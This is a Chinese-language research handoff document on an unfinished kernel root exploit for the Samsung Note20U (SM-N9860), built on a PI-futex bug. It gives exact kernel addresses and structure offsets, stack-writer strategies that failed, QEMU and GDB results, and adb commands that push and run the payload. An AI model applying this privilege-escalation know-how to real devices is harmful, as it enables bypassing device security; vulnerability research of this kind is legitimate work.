# Note20U 临时 Root 研究交接文档

> 交接日期：2026-12-11  
> 目标设备：**SM-N9860 / c2q / 国行 CHC / N9860ZCSDHYD1 / Android 13 / 内核 4.19.113-964403 / SDK 33**  
> 当前结论：**未拿到 root**。本文档只记录研究现场、已验证结论和下一步建议，不是可用 root 包。

---

## 1. 一句话总结

GhostLock（CVE-2026-43499）的 **PI futex 链**和 **QEMU 里的 `rb_erase` 受限写**都已验证成立；但三星真机的 **栈写入器（pselect / MCAST / 集成 sigreturn）** 始终在 writer 前后 panic。

DBY（MatePad 11）的 **`rt_sigreturn` + sigaltstack** 方案已在 clean QEMU 中复现到 consumer 调用，但 GDB 实测发现：

```text
remove_waiter 的 waiter = <kernel stack>
512B copy 目标       = waiter + 0x18
```

即 FPSIMD copy **覆盖不到 waiter 的 `tree_entry` 前 0x18 字节**，所以 DBY 的 `WAITER_IDX=26` 不能直接用于 Note20U 4.19.113。

---

## 2. 设备与安全环境

| 项 | 值 |
|---|---|
| 型号 | SM-N9860 |
| 代号 | c2q |
| CSC | CHC（国行） |
| 构建 | TP1A.220624.014.N9860ZCSDHYD1 |
| 内核 | 4.19.113-964403 |
| Android | 13 / SDK 33 |
| 安全补丁 | 2025-03-01 |
| Bootloader | locked，verified green，warranty 0 |
| 平台 | kona / Snapdragon 865 |
| GPU | Adreno 650（A6xx） |

关键内核配置：

- `KDP_CRED=y`、`KDP_NS=y`、`KDP_DMAP=y`
- `UH_RKP=y`、`DEFEX=y`、`PROCA=y`
- `MODULE_SIG_FORCE=y`
- `PANIC_ON_OOPS=y`、`PANIC_TIMEOUT=-1`
- `CONFIG_USER_NS` **未开**
- `STATIC_USERMODEHELPER` **未开**
- `ASHMEM=y`
- `CONFIG_QCOM_KGSL=y`
- `KALLSYMS_ALL=y`，`VA_BITS=39`，4K pages

设备节点：

- `/dev/ashmem<boot_id>`：shell 可开；普通 `/dev/ashmem` 被拒绝。
- `/dev/kgsl-3d0`：`crw-rw-rw-`，shell 可开。
- `/dev/ion`、`/dev/adsprpc-smd`、`/dev/video*`：`660 system/camera`，shell 不可开。

---

## 3. 当前状态

### 3.1 已成立

- GhostLock 能触发 PI 死锁，`CMP_REQUEUE_PI` 返回 `EDEADLK`（errno 35）。
- QEMU 通用 4.19.113 已证明 `rb_erase` 受限写：
  - 强制 `p=init_task|1, l=refined_jiffies` 后，串口打印 `RBFAKE after target=...`。
- KASLR 在测试 boot 上为 **0**；tracefs 只读泄露成功：
  ```text
  slide-kaslr-ok source=tracefs base=ffffff8008080000 slide=0
  ```
- P0 profile、payload 构建链、设备侦察均已打通。

### 3.2 未成立

- 三星真机 writer 仍然 panic；没有一次成功进入 root 阶段。
- DBY 独立链在 clean QEMU 中能进入 consumer 调用，但因为 `tree_entry` 覆盖缺失，写原语不成立。
- 没有可用的临时 root。

### 3.3 重要产物

| 路径 | 说明 |
|---|---|
| `note20u\STATUS.md` | 早期完整实测记录（内容较旧） |
| `note20u-snapshot-20261031\SNAPSHOT.md` | 快照说明（在 `note20u-snapshot-20261031` 目录内） |
| `note20u-snapshot-20261031.zip` | 完整快照（11.62MB，SHA256 `cfcf0cc283af1bd7b537d8b08f40faac18ed4a6e104c1d9386da964ffa198802`） |
| `note20u-minimal-repro-20261031.zip` | 最小复现工程（0.12MB，SHA256 `b30751653a3aa397d2db9b4ae1fdb504b117e2bf48ee7d68ae0363cd491d1abe`） |
| `note20u\dby-n9860\` | DBY 独立移植源码 + 8.0MB 静态 `dby` |
| `note20u\dby-qemu\` | DBY 的 QEMU 变体/initramfs 源 |
| `note20u\qemu\` | 通用 4.19 Image、initramfs、GDB 脚本 |
| `note20u\targets\n9860-N9860ZCSDHYD1\target.h` | 真实 profile / 偏移 |
| `note20u\out\n986\vmlinux.elf` | Note20U 内核符号；约 58MB |
| `note20u\boot_1793434111204.img` | 原始 boot.img；71MB |

> 注意：`note20u-snapshot-20261031.zip` 生成于 2026-10-31，**不包含**后来的 `dby-n9860`、`dby-qemu`、clean QEMU 内核和最新 GDB 脚本；这些仍在工作区/WSL 中。

---

## 4. 关键地址与偏移

### 4.1 Note20U 内核

| 符号/项 | 地址/值 |
|---|---|
| `_text` / `KIMAGE_TEXT_BASE` | `0xffffff8008080000` |
| `init_task` | `0xffffff800ac2f9c0` |
| `modprobe_path`（vmlinux 符号） | `0xffffff800ac3ded0` |
| `selinux_state` | `0xffffff800c54a000` |
| `.bss` 段（vmlinux.elf） | start `0xffffff800b34400c`，size `0x1000000`，end `0xffffff800c34400c` |
| 镜像末尾候选 | `0xffffff800c54b000` |
| `P0_PAGE_OFFSET` | `0xffffffc000000000` |
| `VMEMMAP_START` | `0xffffffbf00000000` |
| `P0_PHYS_OFFSET` | `0x80000000` |
| `P0_KERNEL_PHYS_LOAD` | `0x80080000` |

`vmlinux.elf` 里 **没有 `__bss_stop` 符号**；`.bss` 段尾和镜像末尾是两个候选，DBY 伪锁槽两种都试过，均未成功。

### 4.2 `task_struct`（Note20U）

| 字段 | 偏移 |
|---|---|
| usage | `0x68` |
| prio | `0xac` |
| normal_prio | `0xb0` |
| pi_lock | `0x8c8` |
| pi_waiters | `0x8e0` |
| pi_top_task | `0x8f0` |
| pi_blocked_on | `0x8f8` |

`mm_struct` 0x400，32 objs/slab，8 pages；`subprocess_info` 0x20…0x68，size 0x70。

### 4.3 Fops 偏移（4.19）

```text
llseek 0x08, read 0x10, write 0x18, read_iter 0x20,
write_iter 0x28, ioctl 0x48, compat 0x50, mmap 0x58,
open 0x68, release 0x78, splice_read 0xc0, show_fdinfo 0xd8
```

### 4.4 栈/P0 常量

```text
SLIDE_PSELECT_WORD_SHIFT 0
SLIDE_PSELECT_NFDS 320
SLIDE_BANK_SLOTS 4
SLIDE_BANK_TASK_OFF 0x1000
SLIDE_BANK_TASK_STRIDE 0x1c0
SLIDE_BANK_LOCK_OFF 0x5200
SLIDE_BANK_SLOT_STRIDE 0x100
SLIDE_TRACEFS_EVENT_ID 72
SLIDE_TRACEFS_WORKER_CALLER_OFF 0x1D7804   # wakeup_kswapd+0x18
SLIDE_TRACEFS_WORKER_CALLER_ALT 0x5F804    # worker_thread+0xa0
```

---

## 5. 已尝试路线与结果

### 5.1 pselect stack writer

- 静态模型：`__arm64_sys_futex` 0x70 + `do_futex` 0x1e0，waiter 在 `do_futex sp+0x48`；`__arm64_sys_pselect6` 0xa0 + `core_sys_select` 0x1c0，fd_set 在 `sp+0x50`；waiter 比 fd_set 晚 8 字节，候选 shift1。
- 实测 shift 0/1/2/3/4/5 都失败；shift10 在 `nfds=320` 下放不下（global word 15 超出 3 个 fd_set）。
- 多数在 `writer-enter` 后 panic；个别更早崩在 `deadlock-accepted`。
- canonical target、NULL fake parent children、sparse seed 都试过，均失败。

相关 payload：`p0shift*.so`、`p0canon.so`、`p0sparse.so`、`p0parent.so`、`p0bankprod.so`。

### 5.2 MCAST writer

静态算出：

```text
__arm64_sys_setsockopt 0x50
ipv6_setsockopt 0x30
do_ipv6_setsockopt 0x210
group_source_req 在 do_ipv6 sp+0x40
MCAST_WAITER_OFF = 0x48
```

两次真机运行都在 writer 之前/附近崩溃，未验证成功。payload：`p0mcast.so`。

### 5.3 集成 sigreturn

- 使用 `SLIDE_STACK_WRITER_SIGRETURN` + `SIGRETURN_FPSIMD_WAITER_OFF=0xD0`（DBY 的 `WAITER_IDX=26`）。
- 预检成功：
  ```text
  fpsimd=1 sve=0 offset=0xd0 records=1
  ```
- 两次真机都在 `deadlock-accepted` 就 panic，未到 writer。

### 5.4 DBY 独立移植

位于 `note20u\dby-n9860\`：

- `prim/`、`signal/`、`tools`、`const.h`、`init_addrs` 已移植；
- 用 NDK r28c 编出 8.0MB 静态 aarch64 `dby`；
- 使用 DBY 的 `waiter_layout[0/1/2]`，已改成 Note20U 4.19 的 **10 qword（0x50）legacy 布局**；
- 不写入时构造成功：
  ```text
  [Prim构造] -EDEADLK 触发成功
  ```
- clean QEMU 里 `TEST_ALT` 成功：
  ```text
  [Prim构造] -EDEADLK 触发成功
  [main] altstack setup returned
  ```
- 真正 `write_link`（layout2 写 0 到 `jiffies_64`）在 clean QEMU 中崩溃：
  ```text
  Unable to handle kernel paging request at bab1d011bab1d011
  pc : _raw_spin_trylock+0x18
  lr : rt_mutex_adjust_prio_chain+0x88
  ```
  `bab1d011...` 是 handler 给 vregs 填的 magic，说明伪 waiter 没覆盖真正字段。

---

## 6. 最关键的 GDB 结果

clean 4.19 QEMU 中：

```text
REMOVE lock=ffffffc03bc91710 waiter=ffffff800a643bb8
COPY   to=ffffff800a643bd0 from=7d96480000 diff=24
```

即：

```text
copy 目标 = waiter + 0x18
```

`rt_mutex_waiter` 4.19 legacy 布局：

```text
waiter+0x00  tree_entry.__rb_parent_color
waiter+0x08  rb_right
waiter+0x10  rb_left
waiter+0x18  pi_tree...
waiter+0x30  task
waiter+0x38  lock
waiter+0x40  prio
waiter+0x48  deadline
```

FPSIMD copy 从 `waiter+0x18` 开始，**tree_entry 三个 qword 完全没有被覆盖**，因此 DBY 的 `WAITER_IDX=26` 在 Note20U 4.19.113 上不成立。

之前 GDB 还测到：

```text
WAITER x0=ffffff800aa3bbb8
FPSIMD ctx=7d90a11ff0 vregs=7d90a12000
```

当时看的是 `restore_fpsimd_context` 的 source（用户 vregs），不是 512B copy 的内核目标；正确断点是 `__arch_copy_from_user` 且 `$x2==512`。

---

## 7. 已排除的替代漏洞

| 方案 | 结论 |
|---|---|
| CVE-2025-21479 / Cheese | 只影响 Adreno **A7xx**；Note20U 是 A6xx（Adreno 650），不适用 |
| CVE-2024-23380 / GPUAF | 2024-07-05 补丁；设备 2025-03-01 已修 |
| DirtyPipe | 5.8+，不适用 |
| DirtyFrag | 缺 `MSG_SPLICE_PAGES`，不适用 |
| nf_tables / overlayfs | `CONFIG_USER_NS` 未开，基本堵死 |
| KSU / LKM | `MODULE_SIG_FORCE=y`，无先验 ARW 不可能 |
| `/dev/ion`、`/dev/adsprpc-smd`、`/dev/video*` | 660，shell 不可开 |
| `/dev/kgsl-3d0` | 世界可写，但 A6xx 公开漏洞基本被 2025-03 覆盖 |
| 非特权 eBPF | 开关是开的（`unprivileged_bpf_disabled=0`），但 4.19 verifier 无已知可用 CVE |
| `perf_event_paranoid=-1` | 可做 info leak，不是现成写原语 |

---

## 8. 构建与运行

### 8.1 Android payload

环境：WSL Ubuntu + Android NDK r28c（`/usr/lib/android-ndk`）。

```bash
cd <snapshot>
make TARGET=n9860-N9860ZCSDHYD1 \
  ANDROID_NDK_HOME=/usr/lib/android-ndk \
  TARGET_CFLAGS="-DTARGET_VALUES_CONFIRMED=1" \
  build/n9860-N9860ZCSDHYD1/cve-2026-43499-app.so
```

真机运行：

```powershell
adb push payloads/gl-helper /data/local/tmp/gl-helper
adb push payloads/cve-2026-43499-app.so /data/local/tmp/n9860.so
adb shell chmod 755 /data/local/tmp/gl-helper
adb shell "SLIDE_SOURCE=p0 EXPLOIT_ATTEMPTS=1 \
  P0_ATTEMPT_TIMEOUT_SEC=115 EXPLOIT_ATTEMPT_TIMEOUT_SEC=600 \
  /data/local/tmp/gl-helper --run-payload /data/local/tmp/n9860.so \
  /data/local/tmp/gl-helper /sdcard/repro.log"
```

> 每次失败可能 panic 重启；`PANIC_ON_OOPS=y`，不要连续重试。

### 8.2 DBY 独立 PoC

```bash
CXX=/usr/lib/android-ndk/toolchains/llvm/prebuilt/linux-x86_64/bin/aarch64-linux-android35-clang++
$CXX -static -O2 -std=c++20 -pthread -I. -include compat.h \
  main.cpp init_addrs.cpp tools.cpp prim/prim.cpp prim/misc.cpp \
  signal/setup_sig.cpp signal/sig_handler.cpp -o dby
```

已编好的二进制：`note20u\dby-n9860\dby`（8.0MB，aarch64 static）。

### 8.3 QEMU clean 4.19

WSL 中已存在：

- `/root/linux-clean/arch/arm64/boot/Image`（clean，19MB）
- `/root/linux-clean/vmlinux`（222MB，带符号）
- `/root/linux-4.19.113/`（早期带 fake 调试补丁的内核）
- `/root/dby-qemu-clean.cpio.gz`
- `/root/qemu-n986/`（启动目录）

启动：

```bash
qemu-system-aarch64 -M virt -cpu cortex-a57 -smp 2 -m 1024 \
  -nographic -no-reboot \
  -kernel /root/linux-clean/arch/arm64/boot/Image \
  -initrd /root/dby-qemu-clean.cpio.gz \
  -append "console=ttyAMA0 rdinit=/init nokaslr"
```

GDB（clean 内核关键符号）：

```text
rt_mutex_init_waiter      0xffffff8008124720
remove_waiter             0xffffff80081244a0
__arch_copy_from_user     0xffffff8008afc640
restore_fpsimd_context    0xffffff800808ab20
```

GDB 脚本在工作区 `note20u\qemu\gdb-dby*.cmd`；核心断点：

```gdb
break *0xffffff80081244a0
# remove_waiter: x1 = waiter
break *0xffffff8008afc640
condition 2 $x2 == 512
# __arch_copy_from_user: x0 = copy 目标
```

---

## 9. 当前卡点与下一步建议

### 卡点

DBY lane 的 512B copy 起点是 `waiter+0x18`，而 `tree_entry` 在 `waiter+0`。缺这 0x18，`rb_erase` 受限写无法按 DBY 布局成立。

### 如果继续，只建议做

1. **找第二个覆盖 `waiter..waiter+0x18` 的 copy 源**：
   - 检查 `rt_sigframe`/`ucontext` 头是否恰好落在 `waiter` 前 0x18；
   - 检查 `setup_return`/`restore_sigframe` 是否有另一段用户可控拷贝。
2. 或者换一条不依赖 `tree_entry` 的 lane（需要重新设计，不建议再盲试 pselect shift）。
3. 在 clean QEMU 中先验证，**不要直接上真机**。

### 不建议

- 再重复 pselect shift 0/1/2/3/4/5；
- 再直接把 DBY `WAITER_IDX=26` 套到 Note20U；
- 在没有新覆盖源的情况下继续真机写入。

---

## 10. 风险与注意事项

- 这不是成品 root；**不要刷 boot/system，不要解 BL**。
- `PANIC_ON_OOPS=y`，失败会重启；不要在唯一主力机上连续尝试。
- 三星 KDP/UH_RKP/DEFEX 会拦截 cred/内核数据篡改；即使写到，也不等于能稳定 root。
- 先备份数据；不要在生产环境跑研究 payload。
- `note20u\STATUS.md` 是早期记录，部分结论已被后续 QEMU/DBY 结果覆盖；以本文档第 6 节为准。

---

## 11. 快速交接清单

- [ ] 读第 3、6、9 节，确认“没有 root”和“tree_entry 缺 0x18”这两个结论。
- [ ] 不要先动真机；先看 `note20u-snapshot-20261031.zip` 和 `note20u\dby-n9860`。
- [ ] 如果继续：在 clean QEMU 里复现 `remove_waiter`/512B copy，确认 `copy_to - waiter == 0x18`。
- [ ] 只有找到额外 0x18 覆盖源，才考虑下一次真机验证。
- [ ] 否则建议停手，改用非 root 方案或换可解 BL 的设备。
